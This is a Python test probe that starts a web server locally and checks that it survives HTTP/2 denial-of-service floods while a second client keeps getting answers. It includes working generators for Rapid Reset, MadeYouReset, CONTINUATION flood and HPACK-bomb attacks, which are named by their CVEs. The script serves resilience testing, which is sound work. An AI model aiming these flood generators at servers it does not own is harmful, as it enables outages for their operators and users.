#!/usr/bin/env python3
"""HTTP/2's floods end in a closed connection, and cost nobody else (SPEC C7).

    python3 scripts/h2_flood_probe.py SERVER [FLOOD...]

Every frame here is legal by itself; the attack is that there is no end of
them. One attacker at a time sends one kind for `LIMIT` seconds, connecting
again whenever it is closed on, while a second client asks for `/` every
10 ms on an HTTP/1.1 connection of its own. A flood passes when

  - each attacking connection was closed within `CLOSED` seconds (a close
    that waits for its client's last octets waits five of them),
  - the server's memory grew by no more than `GROWTH_MB`, and
  - every request of the second client was answered, within `ANSWER_MS`.

The attacker reads what it is sent, except in the `-deaf` floods, where the
answers the server owes have nowhere to go.

  rapid-reset        CVE-2023-44487: ask, and reset at once
  rapid-reset-open   the same before the request has ended
  made-you-reset     CVE-2025-8671: make the server do the resetting
  malformed          the same, by a request that is none
  continuation       a header block that never ends (CVE-2024-27316)
  hpack-bomb         one octet a field, each naming a 4,000-octet one
  ping, settings     frames that must be answered
  priority, *-empty  frames that carry nothing

And one that is no flood, `long-block`: a header block of five full frames,
80 KB, with no more behind it. The server must end the connection there. A
flood cannot show it, being closed on for its thousand frames as well, 16 MB
on.
"""

import os
import socket
import struct
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from hpack import Encoder  # noqa: E402  (the `h2` package's own)
from probelib import fail, footprint_kb, free_port, phase, server, stamp  # noqa: E402

stamp("h2_flood_probe: FAIL")

SERVER, WANT = sys.argv[1], sys.argv[2:]
HOST, PORT = "127.0.0.1", free_port()
LIMIT = 3.0
CLOSED = 7.0
GROWTH_MB = 32
ANSWER_MS = 250

DATA, HEADERS, PRIORITY, RST, SETTINGS, _, PING, GOAWAY, WINDOW, CONT = range(10)
END_STREAM, END_HEADERS = 1, 4


def frame(kind, flags, stream, payload=b""):
    return (struct.pack(">I", len(payload))[1:] + bytes((kind, flags))
            + struct.pack(">I", stream) + payload)


def head(method="GET", path="/"):
    """A block that leaves the table as it found it, so one is good for every
    stream."""
    return Encoder().encode([
        (k, v, True) for k, v in ((":method", method), (":path", path),
                                  (":scheme", "http"), (":authority", "x"))])


def ids():
    return iter(range(1, 0x7FFFFFFF, 2))


GET, POST = head(), head("POST", "/echo")
RESET = struct.pack(">I", 8)


# Each yields buffers of many frames.
def rapid_reset(block=GET, flags=END_HEADERS | END_STREAM, end=(RST, RESET)):
    n = ids()
    while True:
        yield b"".join(frame(HEADERS, flags, i, block) + frame(end[0], 0, i, end[1])
                       for i in (next(n) for _ in range(500)))


def rapid_reset_open():
    return rapid_reset(POST, END_HEADERS)


def made_you_reset():
    return rapid_reset(POST, END_HEADERS, (WINDOW, struct.pack(">I", 0)))


def malformed():
    n, bad = ids(), Encoder().encode([(":method", "GET", True)])
    while True:
        yield b"".join(frame(HEADERS, END_HEADERS | END_STREAM, next(n), bad)
                       for _ in range(500))


def continuation(piece=b"\x00\x01a\x7f\x81\x7e" + b"b" * 381):
    yield frame(HEADERS, 0, 1, GET)
    while True:
        yield frame(CONT, 0, 1, piece) * 1000


def continuation_empty():
    return continuation(b"")


def data_empty():
    yield frame(HEADERS, END_HEADERS, 1, POST)
    while True:
        yield frame(DATA, 0, 1) * 2000


def ping():
    while True:
        yield frame(PING, 0, 0, b"12345678") * 1000


def settings():
    while True:
        yield frame(SETTINGS, 0, 0, struct.pack(">HI", 4, 65535)) * 1000


def priority():
    while True:
        yield frame(PRIORITY, 0, 1, struct.pack(">IB", 0, 1)) * 1000


def hpack_bomb():
    n = ids()
    big = b"\x40\x01a" + b"\x7f\xa1\x1e" + b"b" * 4000
    yield frame(HEADERS, END_HEADERS | END_STREAM, next(n), GET + big)
    while True:
        yield frame(HEADERS, END_HEADERS | END_STREAM, next(n), GET + b"\xbe" * 16000)


# name -> (what it sends, whether the attacker reads)
FLOODS = {
    "rapid-reset": (rapid_reset, True),
    "rapid-reset-open": (rapid_reset_open, True),
    "made-you-reset": (made_you_reset, True),
    "malformed": (malformed, True),
    "continuation": (continuation, True),
    "continuation-empty": (continuation_empty, True),
    "data-empty": (data_empty, True),
    "priority": (priority, True),
    "ping": (ping, True),
    "ping-deaf": (ping, False),
    "settings": (settings, True),
    "settings-deaf": (settings, False),
    "hpack-bomb": (hpack_bomb, True),
}


class Beside(threading.Thread):
    """The second client."""

    def __init__(self):
        super().__init__()
        self.took, self.error, self.done = [], None, threading.Event()

    def run(self):
        try:
            s = socket.create_connection((HOST, PORT), 5)
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            while not self.done.is_set():
                t = time.perf_counter()
                s.sendall(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
                got = s.recv(65536)
                if not got.startswith(b"HTTP/1.1 200"):
                    raise OSError("answered %r" % got[:60])
                self.took.append((time.perf_counter() - t) * 1000)
                time.sleep(0.01)
            s.close()
        except OSError as e:
            self.error = repr(e)


def attack(make, reads):
    """One connection's flood: whether it was closed, after how long, and the
    code of the GOAWAY it was closed with, None if a reset overtook it."""
    s = socket.create_connection((HOST, PORT), 5)
    s.settimeout(0.2)
    heard, closed = b"", False
    begun = time.perf_counter()

    def late():
        return time.perf_counter() - begun >= CLOSED

    try:
        s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + frame(SETTINGS, 0, 0))
        for block in make():
            view = memoryview(block)
            while view and not closed and not late():
                try:
                    view = view[s.send(view):]
                except socket.timeout:
                    pass
                if reads:
                    s.setblocking(False)
                    try:
                        while not closed:
                            got = s.recv(1 << 20)
                            closed = not got
                            heard = (heard + got)[-4096:]
                    except BlockingIOError:
                        pass
                    s.settimeout(0.2)
            if closed or late():
                break
    except OSError:
        closed = True
    s.close()
    at = heard.rfind(frame(GOAWAY, 0, 0, b"12345678")[:9])
    code = struct.unpack(">I", heard[at + 13:at + 17])[0] if 0 <= at <= len(heard) - 17 else None
    return closed, time.perf_counter() - begun, code


def long_block():
    """A block is refused for its size, before it is whole and with nothing
    to follow it."""
    s = socket.create_connection((HOST, PORT), 5)
    s.settimeout(3)
    s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n" + frame(SETTINGS, 0, 0)
              + frame(HEADERS, 0, 1, b"b" * 16384) + frame(CONT, 0, 1, b"b" * 16384) * 4)
    heard = b""
    try:
        while got := s.recv(65536):
            heard += got
    except socket.timeout:
        fail("long-block: 80 KB of one header block, and the server waits for more")
    if heard[-17:-8] != frame(GOAWAY, 0, 0, b"12345678")[:9] or heard[-4:] != b"\0\0\0\x0b":
        fail("long-block: closed without ENHANCE_YOUR_CALM: %r" % heard[-17:])
    print("h2_flood_probe: long-block         refused at 80 KB (11)", flush=True)


def flood(name, pid):
    make, reads = FLOODS[name]
    before = most = footprint_kb(pid)
    beside = Beside()
    beside.start()
    begun, longest, count, codes = time.perf_counter(), 0, 0, set()
    try:
        while time.perf_counter() - begun < LIMIT:
            closed, took, code = attack(make, reads)
            count, longest = count + 1, max(longest, took)
            codes.add(code)
            most = max(most, footprint_kb(pid))
            if not closed:
                fail("%s: a connection was still open after %.1f s of it" % (name, took))
    finally:
        beside.done.set()
        beside.join()
    grew = (most - before) / 1024
    if beside.error:
        fail("%s: the second client: %s" % (name, beside.error))
    worst = max(beside.took)
    if grew > GROWTH_MB:
        fail("%s: the server grew by %.0f MB" % (name, grew))
    if worst > ANSWER_MS:
        fail("%s: the second client waited %.0f ms" % (name, worst))
    print("h2_flood_probe: %-18s %4d connections, each closed within %.2f s (%s), + %.1f MB,"
          " the second client's worst %.1f ms of %d"
          % (name, count, longest, "/".join(sorted(str(c) for c in codes)), grew, worst,
             len(beside.took)), flush=True)
    return worst


def main():
    unknown = [n for n in WANT if n not in FLOODS and n != "long-block"]
    if unknown:
        fail("no flood is named %s" % ", ".join(unknown))
    here = os.path.dirname(os.path.abspath(__file__))
    argv = [SERVER, "h2_app", "--app-dir", os.path.join(here, "smoke"), "--host", HOST,
            "--port", str(PORT), "--http2", "--blocking-threads", "4",
            "--max-keepalive-requests", "0"]
    log = os.path.join(os.environ.get("SMOKE_DIR", "."), "h2-flood.log")
    phase("the server starts")
    with server(argv, (HOST, PORT), log=log) as proc:
        worst = 0
        for name in WANT or [*FLOODS, "long-block"]:
            phase(name)
            if name == "long-block":
                long_block()
            else:
                worst = max(worst, flood(name, proc.pid))
        phase("the server stops")
    if proc.returncode != 0:
        fail("the server exited %s" % proc.returncode)
    print("worst_ms %.1f" % worst)
    print("h2_flood_probe: OK, %s" % (", ".join(WANT) or "%d floods and a long block" % len(FLOODS)))


main()
